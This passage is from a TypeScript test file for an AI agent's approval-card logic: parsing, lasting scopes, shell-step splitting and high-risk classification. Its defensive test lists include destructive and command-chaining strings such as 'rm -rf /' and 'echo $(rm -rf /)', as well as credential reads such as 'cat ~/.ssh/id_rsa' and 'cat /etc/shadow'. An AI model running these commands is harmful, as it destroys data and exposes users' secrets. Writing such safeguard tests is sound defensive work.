import { flush } from "solid-js";
import { afterEach, describe, expect, it } from "vitest";
import type { Approval, ApprovalAudienceView, RecordEvent } from "@/shared/api";
import { setLocale } from "@/shared/i18n";
import {
  APPROVAL_EXPAND_DETAILS_KEY,
  approvalAudience,
  approvalFactLine,
  approvalIntent,
  approvalNoticeKind,
  approvalRequested,
  cautionsOf,
  destructiveApprovalKind,
  externalHostsOf,
  formatApprovalCwd,
  hasSensitiveTarget,
  isDestructiveApproval,
  isHighRiskApproval,
  isVaultFillApproval,
  localScope,
  mergeGroupApprovals,
  parentOf,
  rawApprovalDetail,
  readApprovalExpandDetails,
  rememberApprovalExpandDetails,
  shouldShowDetailsByDefault,
  splitShellCommandSteps,
  visibleApprovalCautions,
  visibleExternalHosts,
} from "@/shared/lib/chat";
import { escapeControls } from "@/shared/lib/format";

afterEach(() => flush(() => setLocale("en-US")));

// An approval whose summary is prose for the User, not a tool-prefixed action.
const shell: Approval = {
  approval: "a1",
  run: "r1",
  bot: "b1",
  chat: "h1",
  action: "act1",
  step: 1,
  tool: "shell",
  summary: 'git status  "two words"',
  reason: "first_use_local",
  rule: null,
};

const scopeShell = (prefix: string) => ({ key: "approval.scope.shell", params: { prefix } });
const scopeFiles = (path: string) => ({ key: "approval.scope.files", params: { path } });
const scopeRoot = { key: "approval.scope.root", params: {} };

describe("approvals", () => {
  it("classifies direct, covering, owner-only, manager-only, and ordinary waits", () => {
    const card: ApprovalAudienceView = {
      approval: "a1",
      conversation: "g1",
      bot: "b1",
      tool: "shell",
      cautions: [],
      waiting_on: "u2",
      decided: null,
      can_answer: true,
    };
    expect(approvalNoticeKind({ ...card, direct: true }, "u1")).toBeNull();
    expect(approvalNoticeKind({ ...card, direct: false }, "u1")).toBe("cover");
    expect(
      approvalNoticeKind({ ...card, direct: false, can_answer: false, owner_only: true }, "u1"),
    ).toBe("owner");
    expect(
      approvalNoticeKind(
        { ...card, direct: false, can_answer: false, reason: "space_management" },
        "u1",
      ),
    ).toBe("manager");
    expect(
      approvalNoticeKind({ ...card, direct: false, can_answer: false, reason: "rule" }, "u1"),
    ).toBe("waiting");
    // Older servers lack `direct`; the waiting owner + can_answer still reads L1.
    expect(approvalNoticeKind(card, "u2")).toBeNull();
    expect(approvalNoticeKind(card, "u1")).toBe("cover");
    expect(approvalNoticeKind({ ...card, decided: true, direct: false }, "u1")).toBeNull();
  });

  it("accepts a live first app-control approval and its Local scope", () => {
    const event: RecordEvent = {
      seq: "1",
      kind: "neha.approval.requested",
      version: 1,
      at: "2026-01-01T00:00:00.000Z",
      author: { kind: "user", id: "u1" },
      data: {
        approval: "a1",
        run: "r1",
        bot: "b1",
        chat: "h1",
        action: "act1",
        tool: "app_click",
        summary: "Click Save",
        reason: "first_app_control",
        lasting_scope: { app_control: { computer: "p1" } },
      },
    } as unknown as RecordEvent;
    expect(approvalRequested(event)).toMatchObject({
      reason: "first_app_control",
      lasting_scope: { app_control: { computer: "p1" } },
      seq: "1",
    });
  });

  it("shows a live SSH and transfer card, which each carry their own reason", () => {
    for (const [reason, tool, scope] of [
      ["ssh_action", "shell", { shell: { prefix: "uname" } }],
      ["cross_computer_pivot", "transfer_file", null],
    ] as const) {
      const event = {
        seq: "9",
        kind: "neha.approval.requested",
        version: 1,
        at: "2026-01-01T00:00:00.000Z",
        author: { kind: "user", id: "u1" },
        data: {
          approval: "a9",
          run: "r9",
          bot: "b9",
          chat: "h1",
          action: "act9",
          tool,
          summary: "run it",
          reason,
          ...(scope ? { lasting_scope: scope } : {}),
        },
      } as unknown as RecordEvent;
      // A reason this parser does not name is a Card the browser never shows.
      expect(approvalRequested(event)).toMatchObject({ reason, tool });
    }
  });

  it("accepts a computer-permission card and names its target Computer", () => {
    const event = {
      seq: "11",
      kind: "neha.approval.requested",
      version: 1,
      at: "2026-01-01T00:00:00.000Z",
      author: { kind: "user", id: "u1" },
      data: {
        approval: "a11",
        run: "r11",
        bot: "b11",
        chat: "h1",
        action: "act11",
        tool: "app_act",
        summary: "要在「My MacBook」上查看和操作桌面应用，请先在系统设置中开启辅助功能权限。",
        reason: "computer_permission",
        computer: "c2",
      },
    } as unknown as RecordEvent;
    expect(approvalRequested(event)).toMatchObject({
      reason: "computer_permission",
      computer: "c2",
      tool: "app_act",
    });
  });

  it("accepts app-access and foreground cards with their application and app grant", () => {
    const app = {
      app_id: "com.apple.Safari",
      app_name: "Safari",
      window_title: "Release notes",
      also_allow_local: true,
    };
    const scope = {
      app_grant: {
        computer: "c2",
        app_id: app.app_id,
        app_name: app.app_name,
        allow_foreground: false,
        also_allow_local: true,
      },
    };
    for (const reason of ["app_access", "app_foreground"] as const) {
      const event = {
        seq: "12",
        kind: "neha.approval.requested",
        version: 1,
        at: "2026-01-01T00:00:12.000Z",
        author: { kind: "bot", id: "b1" },
        data: {
          approval: "a12",
          run: "r12",
          bot: "b1",
          chat: "h1",
          action: "act12",
          tool: "app_act",
          summary: "app_act: click → type",
          reason,
          computer: "c2",
          app,
          lasting_scope: scope,
        },
      } as unknown as RecordEvent;
      expect(approvalRequested(event)).toMatchObject({ reason, app, lasting_scope: scope });
      expect(localScope(approvalRequested(event) as Approval)).toBeNull();

      const audience = {
        ...event,
        data: {
          approval: "a12",
          conversation: "g1",
          bot: "b1",
          tool: "app_act",
          reason,
          app,
          lasting_scope: scope,
          cautions: [],
          waiting_on: "u1",
          decided: null,
          can_answer: true,
        },
      } as unknown as RecordEvent;
      expect(approvalAudience(audience)).toMatchObject({ reason, app, lasting_scope: scope });
    }
  });

  it("carries an outgoing draft through the request and audience projections", () => {
    const outgoingDraft = {
      source: "email",
      kind: "email",
      values: {
        to: "ada@example.com",
        subject: "Weekly update",
        body: "Hello.",
      },
      binding: { flags: { to: "--to", subject: "--subject", body: "--body" } },
    };
    const event = {
      seq: "10",
      kind: "neha.approval.requested",
      version: 2,
      at: "2026-01-01T00:00:00.000Z",
      author: { kind: "bot", id: "b1" },
      data: {
        approval: "a1",
        run: "r1",
        bot: "b1",
        chat: "h1",
        action: "act1",
        tool: "run_skill_script",
        summary: "run_skill_script: mail-send",
        reason: "rule",
        outgoing_draft: outgoingDraft,
      },
    } as unknown as RecordEvent;
    expect(approvalRequested(event)).toMatchObject({
      approval: "a1",
      outgoing_draft: outgoingDraft,
    });

    // The old event version strips the field; the card keeps the ordinary
    // shape and never invents a draft.
    const legacy = {
      ...event,
      version: 1,
      data: { ...(event.data as Record<string, unknown>) },
    } as unknown as RecordEvent;
    delete (legacy.data as Record<string, unknown>).outgoing_draft;
    expect(approvalRequested(legacy)?.outgoing_draft).toBeUndefined();

    const audience = {
      ...event,
      data: {
        approval: "a1",
        conversation: "g1",
        bot: "b1",
        tool: "run_skill_script",
        cautions: [],
        waiting_on: "u1",
        decided: true,
        can_answer: false,
        outgoing_draft: outgoingDraft,
        decided_outgoing_draft: {
          to: "final@example.com",
          subject: "Final",
          body: "Sent.",
        },
      },
    } as unknown as RecordEvent;
    expect(approvalAudience(audience)).toMatchObject({
      outgoing_draft: outgoingDraft,
      decided_outgoing_draft: {
        to: "final@example.com",
        subject: "Final",
        body: "Sent.",
      },
    });

    // A malformed draft is ignored rather than rendered half-read.
    const malformed = {
      ...event,
      data: { ...(event.data as Record<string, unknown>), outgoing_draft: { source: "email" } },
    } as unknown as RecordEvent;
    expect(approvalRequested(malformed)?.outgoing_draft).toBeUndefined();
  });

  it("shows the cautions the Space names, and invents none", () => {
    expect(cautionsOf({ ...shell, cautions: ["not_undoable", "shares_data"] })).toEqual([
      "not_undoable",
      "shares_data",
    ]);
    // The client never derives a caution from the tool: a record that names
    // none shows none, whatever the tool.
    expect(cautionsOf({ ...shell, cautions: [] })).toEqual([]);
    expect(cautionsOf({ ...shell, tool: "write_file" })).toEqual([]);
    expect(cautionsOf(shell)).toEqual([]);
    // A caution written by a later build is dropped rather than shown as an
    // identifier the reader cannot understand.
    expect(
      cautionsOf({
        ...shell,
        cautions: ["not_undoable", "changes_everything"],
      } as unknown as Approval),
    ).toEqual(["not_undoable"]);
  });

  it("derives the scope an Always allow would cover, as the Space does", () => {
    const file = (path: unknown, summary = "write_file: logs/out.txt") => ({
      ...shell,
      tool: "write_file",
      arguments: { path },
      summary,
    });

    // The arguments come first; the summary only speaks when they are absent.
    expect(
      localScope({ ...shell, arguments: { command: "git status" }, summary: "shell: rm -rf /" }),
    ).toEqual(scopeShell("git status"));
    expect(localScope(file("cache/tmp.txt"))).toEqual(scopeFiles("cache"));
    expect(
      localScope({ ...shell, tool: "write_file", arguments: { path: "out/report.pdf" } }),
    ).toEqual(scopeFiles("out"));
    // A summary names the action after its tool; other prose names nothing.
    expect(
      localScope({ ...shell, tool: "write_file", summary: "write_file: logs/out.txt" }),
    ).toEqual(scopeFiles("logs"));
    expect(localScope({ ...shell, summary: "shell: printf hi" })).toEqual(scopeShell("printf"));
    expect(
      localScope({ ...shell, tool: "read_file", summary: "read_file on this Computer" }),
    ).toBeNull();
    expect(localScope(shell)).toBeNull();
    // A bare name sits in the Workspace root, which has its own words.
    expect(localScope(file("notes.txt"))).toEqual(scopeRoot);
    expect(localScope(file(""))).toEqual(scopeRoot);
    expect(localScope(file("/etc/passwd"))).toEqual(scopeFiles("/etc"));
    // The machine reads the path once, so "." steps and doubled separators go.
    expect(localScope(file("logs/./a//b.txt"))).toEqual(scopeFiles("logs/a"));
    // A directory that differs by a trailing space stays its own.
    expect(localScope(file("logs /a"))).toEqual(scopeFiles("logs "));
    // The Space derives nothing from a path that is blank or leaves the Workspace.
    for (const path of ["../x", "logs/../x", "/../x", "   "]) {
      expect(localScope(file(path))).toBeNull();
    }
    expect(localScope(file(42, "write_file:  "))).toBeNull();
    expect(localScope({ ...shell, tool: "unknown_tool" })).toBeNull();
    expect(localScope({ ...shell, arguments: { command: "   " }, summary: "shell: " })).toBeNull();
  });

  it("derives no lasting local scope for a dangerous first word or compound command", () => {
    const command = (value: string, path_style?: Approval["path_style"]) =>
      localScope({ ...shell, path_style, arguments: { command: value } });

    for (const value of [
      "rm -rf /",
      "/bin/sh -c whoami",
      "/usr/bin/python3.12 -m http.server",
      "pwsh.exe Get-ChildItem",
      "node20 script.js",
      "FOO=bar ls",
      "sudo ls",
      "git status; rm -rf /",
      "git status && rm -rf /",
      "echo $(rm -rf /)",
      "cat <(echo hi)",
      "git status > out.txt",
      "git status\nrm -rf /",
      "git -C /repo status",
      "git --version",
      "docker compose",
      "docker compose up; rm -rf /",
      "neha task",
    ]) {
      expect(command(value), value).toBeNull();
    }
    // Windows paths are not POSIX escapes: the basename still decides.
    expect(command("C:\\Windows\\System32\\cmd.exe /c dir", "windows")).toBeNull();
    expect(command("C:\\Tools\\cargo.exe test", "windows")).toEqual(scopeShell("cargo test"));
    expect(command("/usr/bin/cargo test")).toEqual(scopeShell("cargo test"));
    expect(command("docker compose up -d")).toEqual(scopeShell("docker compose up"));
    expect(command("docker run --rm image")).toEqual(scopeShell("docker run"));
    expect(command("gh pr list")).toEqual(scopeShell("gh pr"));
    expect(command("neha task list --json")).toEqual(scopeShell("neha task list"));
    expect(command("make build")).toEqual(scopeShell("make"));
    // Quoted operators stay text, so the command still has a usable prefix.
    expect(command("echo 'a; b'")).toEqual(scopeShell("echo"));
    expect(command('printf "a; b"')).toEqual(scopeShell("printf"));
  });

  it("carries review_unavailable from a live event or audience projection", () => {
    const event = {
      seq: "11",
      kind: "neha.approval.requested",
      version: 2,
      at: "2026-01-01T00:00:11.000Z",
      author: { kind: "bot", id: "b1" },
      acting: "u1",
      data: {
        approval: "a11",
        run: "r11",
        bot: "b1",
        chat: "h1",
        action: "act11",
        tool: "shell",
        summary: "shell: ls",
        reason: "rule",
        review_unavailable: true,
      },
    } as unknown as RecordEvent;
    expect(approvalRequested(event)).toMatchObject({ review_unavailable: true });
    const older = {
      ...event,
      data: { ...(event.data as Record<string, unknown>) },
    } as unknown as RecordEvent;
    delete (older.data as Record<string, unknown>).review_unavailable;
    expect(approvalRequested(older)).not.toHaveProperty("review_unavailable");

    const audience = {
      ...event,
      data: {
        approval: "a11",
        conversation: "g1",
        bot: "b1",
        tool: "shell",
        summary: "shell: ls",
        reason: "rule",
        cautions: [],
        waiting_on: "u1",
        decided: null,
        can_answer: true,
        review_unavailable: true,
      },
    } as unknown as RecordEvent;
    expect(approvalAudience(audience)).toMatchObject({ review_unavailable: true });
    const olderAudience = {
      ...audience,
      data: { ...(audience.data as Record<string, unknown>) },
    } as unknown as RecordEvent;
    delete (olderAudience.data as Record<string, unknown>).review_unavailable;
    expect(approvalAudience(olderAudience)).not.toHaveProperty("review_unavailable");
  });

  it("carries review_failed from a live event or audience projection", () => {
    const event = {
      seq: "12",
      kind: "neha.approval.requested",
      version: 2,
      at: "2026-01-01T00:00:12.000Z",
      author: { kind: "bot", id: "b1" },
      acting: "u1",
      data: {
        approval: "a12",
        run: "r12",
        bot: "b1",
        chat: "h1",
        action: "act12",
        tool: "shell",
        summary: "shell: ls",
        reason: "rule",
        review_failed: true,
      },
    } as unknown as RecordEvent;
    expect(approvalRequested(event)).toMatchObject({ review_failed: true });
    const older = {
      ...event,
      data: { ...(event.data as Record<string, unknown>) },
    } as unknown as RecordEvent;
    delete (older.data as Record<string, unknown>).review_failed;
    expect(approvalRequested(older)).not.toHaveProperty("review_failed");

    const audience = {
      ...event,
      data: {
        approval: "a12",
        conversation: "g1",
        bot: "b1",
        tool: "shell",
        summary: "shell: ls",
        reason: "rule",
        cautions: [],
        waiting_on: "u1",
        decided: null,
        can_answer: true,
        review_failed: true,
      },
    } as unknown as RecordEvent;
    expect(approvalAudience(audience)).toMatchObject({ review_failed: true });
    const olderAudience = {
      ...audience,
      data: { ...(audience.data as Record<string, unknown>) },
    } as unknown as RecordEvent;
    delete (olderAudience.data as Record<string, unknown>).review_failed;
    expect(approvalAudience(olderAudience)).not.toHaveProperty("review_failed");
  });

  it("splits shell command display steps only at top-level boundaries", () => {
    expect(splitShellCommandSteps("git status --short && git diff --stat")).toEqual([
      "git status --short &&",
      "git diff --stat",
    ]);
    expect(splitShellCommandSteps("gh pr view 1619; gh pr checks 1619")).toEqual([
      "gh pr view 1619;",
      "gh pr checks 1619",
    ]);
    expect(splitShellCommandSteps("git branch --show-current\ngit log --oneline -3")).toEqual([
      "git branch --show-current",
      "git log --oneline -3",
    ]);
    expect(
      splitShellCommandSteps(
        "cd repo && git status --short | head -20 && echo '--- PR ---' && gh pr view 1 2>&1 | head -40",
      ),
    ).toEqual([
      "cd repo &&",
      "git status --short | head -20 &&",
      "echo '--- PR ---' &&",
      "gh pr view 1 2>&1 | head -40",
    ]);
    // Redirections and quoted separators stay inside their step.
    expect(splitShellCommandSteps("echo 'a && b' > out.txt && echo \"c; d\"")).toEqual([
      "echo 'a && b' > out.txt &&",
      'echo "c; d"',
    ]);
    expect(splitShellCommandSteps("echo 'a; b'")).toEqual(["echo 'a; b'"]);
  });

  it("falls back to the complete command when display splitting is uncertain", () => {
    for (const command of [
      "echo 'unterminated && ls",
      'echo "unterminated; ls',
      "cat <<EOF\nbody\nEOF",
      "echo $(ls && pwd)",
      "echo `ls && pwd`",
      "(cd repo && make)",
      "echo a\\;b && ls",
      "echo a &",
      "echo a &&",
      "echo a # comment && ls",
    ]) {
      expect(splitShellCommandSteps(command), command).toEqual([command]);
    }
  });

  it("finds the directory a path sits in", () => {
    expect(parentOf("notes.txt")).toBe(".");
    expect(parentOf("logs/deep/a.txt")).toBe("logs/deep");
    expect(parentOf("/etc/passwd")).toBe("/etc");
    expect(parentOf("/passwd")).toBe("/");
  });

  it("shows control characters as escapes and keeps whitespace", () => {
    expect(escapeControls("printf \u001b[31mred\u001b[0m\rnext")).toBe(
      "printf \\u{1b}[31mred\\u{1b}[0m\\u{d}next",
    );
    expect(escapeControls("a\u202eb.txt")).toBe("a\\u{202e}b.txt");
    expect(escapeControls("two\tlines\nand more")).toBe("two\tlines\nand more");
  });

  it("reads a Subagent's title and Thread from a Group audience Approval", () => {
    const event: RecordEvent = {
      seq: "2",
      kind: "neha.approval.requested",
      version: 1,
      at: "2026-01-01T00:00:02.000Z",
      author: { kind: "bot", id: "b1" },
      acting: "u2",
      data: {
        approval: "a2",
        conversation: "g1",
        thread: "t1",
        bot: "b1",
        tool: "shell",
        cautions: [],
        waiting_on: "u2",
        decided: null,
        can_answer: true,
        subagent_title: "Research",
        review_reason: "the request asked for this",
      },
    };
    expect(approvalAudience(event)).toMatchObject({
      conversation: "g1",
      thread: "t1",
      waiting_on: "u2",
      subagent_title: "Research",
      review_reason: "the request asked for this",
    });
    // A projection that names no Subagent shows no title rather than an
    // identifier, and one that names no Thread leaves placement to the Card.
    expect(
      approvalAudience({
        ...event,
        data: { ...event.data, subagent_title: undefined, thread: undefined },
      }),
    ).not.toHaveProperty("subagent_title");
    expect(
      approvalAudience({ ...event, data: { ...event.data, review_reason: undefined } }),
    ).not.toHaveProperty("review_reason");
    expect(
      approvalAudience({
        ...event,
        data: { ...event.data, review_context: "process_wake_external" },
      }),
    ).toMatchObject({ review_context: "process_wake_external" });
    expect(
      approvalAudience({
        ...event,
        data: { ...event.data, review_context: "unknown_value" },
      } as unknown as RecordEvent),
    ).not.toHaveProperty("review_context");
  });

  it("passes a live audience projection's intent fields through to the Group card", () => {
    const event = {
      seq: "5",
      kind: "neha.approval.requested",
      version: 2,
      at: "2026-01-01T00:00:05.000Z",
      author: { kind: "bot", id: "b1" },
      acting: "u2",
      data: {
        approval: "a5",
        conversation: "g1",
        bot: "b1",
        computer: "c1",
        action: "act5",
        tool: "shell",
        arguments: { command: "rm -rf build", summary: "清理旧构建产物" },
        summary: "shell: rm -rf build",
        reason: "rule",
        ambiguous: true,
        review_reason: "the command follows external content",
        cautions: ["not_undoable"],
        lasting_scope: { shell: { prefix: "rm" } },
        cwd: "/home/ada/project",
        waiting_on: "u2",
        decided: null,
        expires_at: "2026-01-01T00:15:00.000Z",
        expired: false,
        can_answer: true,
      },
    } as unknown as RecordEvent;
    expect(approvalAudience(event)).toMatchObject({
      approval: "a5",
      conversation: "g1",
      computer: "c1",
      action: "act5",
      tool: "shell",
      arguments: { command: "rm -rf build", summary: "清理旧构建产物" },
      summary: "shell: rm -rf build",
      reason: "rule",
      // A Group card keeps an ambiguous command open, so the flag travels.
      ambiguous: true,
      review_reason: "the command follows external content",
      cautions: ["not_undoable"],
      lasting_scope: { shell: { prefix: "rm" } },
      cwd: "/home/ada/project",
      expires_at: "2026-01-01T00:15:00.000Z",
      can_answer: true,
    });
    // An older Space states no flag, and a stated `false` is not ambiguous:
    // neither may a Group card read as ambiguous.
    const older = { ...(event.data as Record<string, unknown>) };
    delete older.ambiguous;
    for (const data of [older, { ...older, ambiguous: false }]) {
      expect(approvalAudience({ ...event, data } as unknown as RecordEvent)).not.toHaveProperty(
        "ambiguous",
      );
    }

    // A malformed arguments value is ignored rather than rendered half-read;
    // a reason this client does not know is dropped like an unknown caution.
    const malformed = {
      ...event,
      data: {
        ...(event.data as Record<string, unknown>),
        arguments: ["not", "an", "object"],
        reason: "future_reason",
        expired: true,
      },
    } as unknown as RecordEvent;
    const audience = approvalAudience(malformed);
    expect(audience).not.toHaveProperty("arguments");
    expect(audience).not.toHaveProperty("reason");
    expect(audience).toMatchObject({ expired: true });
  });

  it("extracts only a trustworthy model intent phrase from approval arguments", () => {
    expect(
      approvalIntent({
        tool: "shell",
        arguments: { command: "rm -rf build", summary: "清理旧构建产物" },
      }),
    ).toBe("清理旧构建产物");
    expect(approvalIntent({ tool: "shell", arguments: { summary: "正在检查测试" } })).toBe(
      "检查测试",
    );
    expect(
      approvalIntent({ tool: "shell", arguments: { summary: "Check deployment config" } }),
    ).toBe("Check deployment config");
    expect(
      approvalIntent({
        tool: "process_start",
        arguments: { command: "npm run dev", label: "启动本地服务" },
      }),
    ).toBe("启动本地服务");
    expect(approvalIntent({ tool: "run_skill_script", arguments: { summary: "汇总周报" } })).toBe(
      "汇总周报",
    );
    expect(approvalIntent({ tool: "screen_act", arguments: { summary: "点击登录按钮" } })).toBe(
      "点击登录按钮",
    );

    // The phrase is bounded, kept to one line, and control-escaped.
    expect(approvalIntent({ tool: "shell", arguments: { summary: "检查\u202e部署\n配置" } })).toBe(
      "检查\\u{202e}部署 配置",
    );
    expect(approvalIntent({ tool: "shell", arguments: { summary: "检".repeat(100) } })).toBe(
      `${"检".repeat(79)}…`,
    );

    // Deterministic fallbacks, missing values, and external tools never
    // become the Bot's words.
    const noIntent: Parameters<typeof approvalIntent>[0][] = [
      { tool: "shell", arguments: { command: "git status", summary: "git status" } },
      { tool: "shell", arguments: { summary: "printf hi > a.txt" } },
      { tool: "shell", arguments: { summary: "./deploy.sh" } },
      { tool: "shell", arguments: { command: "ls" } },
      { tool: "shell", arguments: { summary: "正在" } },
      { tool: "run_skill_script", arguments: { summary: "weekly-report / collect.sh" } },
      { tool: "screen_act", arguments: { summary: "click → type → key" } },
      { tool: "process_start", arguments: { label: "process_start" } },
      { tool: "write_file", arguments: { summary: "write file" } },
      { tool: "shell", server: "s1", arguments: { summary: "检查配置" } },
      { tool: "shell", arguments: null },
      { tool: "shell", arguments: { summary: 42 } },
    ];
    for (const approval of noIntent) {
      expect(approvalIntent(approval)).toBeNull();
    }
  });

  it("classifies high-risk vs routine approvals through one authoritative predicate", () => {
    const routine = {
      tool: "shell",
      arguments: { command: "git status", summary: "检查配置" },
      reason: "rule" as const,
      cautions: ["not_undoable"] as Approval["cautions"],
    };
    // Routine non-destructive commands with a clear intent or readable fact fold.
    expect(isHighRiskApproval(routine)).toBe(false);
    expect(shouldShowDetailsByDefault(routine)).toBe(false);
    expect(isHighRiskApproval({ ...routine, reason: "first_use_local" })).toBe(false);
    expect(
      isHighRiskApproval({
        tool: "process_start",
        path_style: "windows",
        arguments: { command: "node .\\dsh-724836-milestones.cjs --json" },
        reason: "rule",
        cautions: ["not_undoable"],
      }),
    ).toBe(false);
    expect(
      isHighRiskApproval({
        tool: "write_file",
        summary: "write_file: notes.txt",
        reason: "rule",
        cautions: ["not_undoable"],
      }),
    ).toBe(false);
    // A clean single-stage review command with clear intent also folds details.
    expect(isHighRiskApproval({ ...routine, reason: "review" })).toBe(false);

    // Boundary reasons always stay high-risk.
    for (const reason of ["ssh_action", "cross_computer_pivot", "space_management"]) {
      expect(isHighRiskApproval({ ...routine, reason }), reason).toBe(true);
      expect(shouldShowDetailsByDefault({ ...routine, reason }), reason).toBe(true);
    }

    // Review cards with unsafe shell syntax, external hosts, or missing intent stay open.
    expect(
      isHighRiskApproval({
        ...routine,
        reason: "review",
        arguments: { command: "git status && echo done", summary: "检查配置" },
      }),
    ).toBe(true);
    expect(
      isHighRiskApproval({
        ...routine,
        reason: "review",
        arguments: { command: "curl https://api.example.com/data", summary: "拉取数据" },
      }),
    ).toBe(true);
    expect(
      isHighRiskApproval({
        tool: "write_file",
        summary: "write_file: notes.txt",
        reason: "review",
      }),
    ).toBe(true);

    // Security/data-sharing cautions and unknown cautions force high-risk;
    // routine not_undoable on non-destructive actions does not.
    for (const caution of ["changes_security", "shares_data"] as const) {
      expect(isHighRiskApproval({ ...routine, cautions: [caution] }), caution).toBe(true);
    }
    expect(
      isHighRiskApproval({
        ...routine,
        cautions: ["future_caution"] as unknown as Approval["cautions"],
      }),
    ).toBe(true);

    // Destructive actions, outgoing drafts, and ambiguous forms stay high-risk.
    expect(
      isHighRiskApproval({
        ...routine,
        arguments: { command: "rm -rf build/cache", summary: "清理缓存" },
      }),
    ).toBe(true);
    expect(isHighRiskApproval({ ...routine, outgoing_draft: { source: "email" } })).toBe(true);
    expect(isHighRiskApproval({ ...routine, ambiguous: true })).toBe(true);
    expect(isHighRiskApproval({ ...routine, ambiguous: false })).toBe(false);

    // Neither trustworthy intent nor readable fact stays open.
    expect(
      isHighRiskApproval({
        tool: "shell",
        arguments: { command: "printf hi > a.txt" },
        reason: "rule",
      }),
    ).toBe(true);
  });

  it("forces Vault secret fills, unattributed screen actions, and sensitive shell or file targets open", () => {
    const lowRisk = {
      tool: "shell",
      arguments: { command: "git status", summary: "检查配置" },
      reason: "rule" as const,
      cautions: [] as Approval["cautions"],
    };
    expect(isHighRiskApproval(lowRisk)).toBe(false);

    // screen_act without trustworthy intent stays open; with intent it can fold
    // unless it fills a Vault secret.
    const clickWithIntent = {
      ...lowRisk,
      tool: "screen_act",
      arguments: { actions: [{ kind: "left_click", x: 10, y: 20 }], summary: "点击保存按钮" },
    };
    expect(approvalIntent(clickWithIntent)).toBe("点击保存按钮");
    expect(isHighRiskApproval(clickWithIntent)).toBe(false);
    const clickWithoutIntent = {
      ...lowRisk,
      tool: "screen_act",
      arguments: { actions: [{ kind: "left_click", x: 10, y: 20 }], summary: "click" },
    };
    expect(isHighRiskApproval(clickWithoutIntent)).toBe(true);
    const vaultFill = {
      ...lowRisk,
      tool: "screen_act",
      arguments: {
        actions: [{ kind: "type_secret", entry: "bank", field: "password" }],
        summary: "填写银行密码",
      },
    };
    expect(approvalIntent(vaultFill)).toBe("填写银行密码");
    expect(isHighRiskApproval(vaultFill)).toBe(true);

    // Sensitive shell / process_start commands stay open under routine rules.
    for (const tool of ["shell", "process_start"] as const) {
      for (const command of [
        "cat ~/.ssh/id_rsa",
        "cat ~/.ssh/id_ed25519",
        "cat .env",
        "cat ~/.aws/credentials",
        "cat ~/.gnupg/secring.gpg",
        "cat ~/.npmrc",
        "cat ~/.pypirc",
        "cat ~/.netrc",
        "cat /etc/shadow",
        "ls /run/secrets",
        "printenv",
        "env",
        "set",
      ]) {
        const card = {
          ...lowRisk,
          tool,
          arguments: {
            command,
            ...(tool === "process_start" ? { label: "检查配置" } : { summary: "检查配置" }),
          },
        };
        expect(hasSensitiveTarget(card), `${tool}: ${command}`).toBe(true);
        expect(isHighRiskApproval(card), `${tool}: ${command}`).toBe(true);
      }
    }

    // Sensitive file paths on file and transfer tools stay open too.
    for (const tool of ["read_file", "write_file", "list_files", "transfer_file"] as const) {
      for (const path of [
        "/home/ada/.ssh/id_rsa",
        "/home/ada/.ssh/id_ed25519",
        ".env",
        "/app/.env.local",
        "/home/ada/.aws/credentials",
        "/home/ada/.gnupg/pubring.kbx",
        "/home/ada/.npmrc",
        "/home/ada/.pypirc",
        "/home/ada/.netrc",
        "/etc/shadow",
      ]) {
        const card = {
          tool,
          arguments: { path },
          reason: "rule",
          cautions: [] as Approval["cautions"],
        };
        expect(hasSensitiveTarget(card), `${tool}: ${path}`).toBe(true);
        expect(isHighRiskApproval(card), `${tool}: ${path}`).toBe(true);
      }
    }

    // Ordinary non-sensitive commands and files stay low risk.
    for (const command of ["git status", "npm test", "echo ok"]) {
      expect(
        isHighRiskApproval({
          ...lowRisk,
          arguments: { command, summary: "检查配置" },
        }),
        command,
      ).toBe(false);
    }
  });

  it("remembers the low-risk fold preference in browser storage", () => {
    localStorage.removeItem(APPROVAL_EXPAND_DETAILS_KEY);
    expect(readApprovalExpandDetails()).toBe(false);
    rememberApprovalExpandDetails(true);
    expect(localStorage.getItem("neha.approval.expandDetails")).toBe("true");
    expect(readApprovalExpandDetails()).toBe(true);
    rememberApprovalExpandDetails(false);
    expect(localStorage.getItem("neha.approval.expandDetails")).toBe("false");
    expect(readApprovalExpandDetails()).toBe(false);
    localStorage.removeItem(APPROVAL_EXPAND_DETAILS_KEY);
  });

  it("leaves decided and expired audience projections to their own subset", () => {
    // A decision or an expiry projects its own smaller subset; the ask's
    // identity fields are absent, so neither becomes a full audience Card.
    const decided: RecordEvent = {
      seq: "3",
      kind: "neha.approval.decided",
      version: 1,
      at: "2026-01-01T00:00:03.000Z",
      author: { kind: "bot", id: "b1" },
      acting: "u2",
      data: {
        approval: "a3",
        conversation: "g1",
        subagent_title: null,
        thread: null,
        decided: true,
        can_answer: false,
      },
    };
    const expired: RecordEvent = {
      seq: "4",
      kind: "neha.approval.expired",
      version: 1,
      at: "2026-01-01T00:00:04.000Z",
      author: { kind: "bot", id: "b1" },
      acting: "u2",
      data: {
        approval: "a3",
        conversation: "g1",
        subagent_title: null,
        thread: null,
        expired: true,
        can_answer: false,
      },
    };
    expect(approvalAudience(decided)).toBeNull();
    expect(approvalAudience(expired)).toBeNull();
  });

  it("keeps the Subagent title a Group read adds to a waiting Card", () => {
    const shown: ApprovalAudienceView = {
      approval: "a3",
      conversation: "g1",
      bot: "b1",
      tool: "shell",
      cautions: [],
      waiting_on: "u2",
      decided: null,
      can_answer: true,
    };
    const listed = { ...shown, thread: "t1", subagent_title: "Research" };
    // The live projection carried no title; the Space's read adds the source.
    expect(mergeGroupApprovals([listed], [shown])).toEqual([
      expect.objectContaining({ subagent_title: "Research", thread: "t1" }),
    ]);
    // A verdict still replaces the waiting Card, and keeps the title with it.
    expect(mergeGroupApprovals([{ ...listed, decided: true }], [shown])[0]).toMatchObject({
      decided: true,
      subagent_title: "Research",
    });
    // Complete Acting User cards also keep the Thread placement a Group read
    // supplies so answered Subagent cards stay in their Thread after completion.
    const shownOwn: Approval = { ...shell, chat: "g1", decided: true };
    const listedOwn: Approval = {
      ...shell,
      chat: "g1",
      thread: "t1",
      subagent_title: "Research",
    };
    expect(mergeGroupApprovals([listedOwn], [shownOwn])[0]).toMatchObject({
      decided: true,
      thread: "t1",
      subagent_title: "Research",
    });
  });

  it("flags only genuinely destructive actions and preserves security/data cautions", () => {
    // Routine shell/process/write/script calls drop noisy not_undoable.
    for (const routine of [
      { ...shell, tool: "shell", arguments: { command: "npm test" }, cautions: ["not_undoable"] },
      {
        ...shell,
        tool: "process_start",
        arguments: { command: "node scripts/dsh-724836-milestones.cjs" },
        cautions: ["not_undoable"],
      },
      {
        ...shell,
        tool: "write_file",
        summary: "write_file: notes.txt",
        cautions: ["not_undoable"],
      },
      {
        ...shell,
        tool: "run_skill_script",
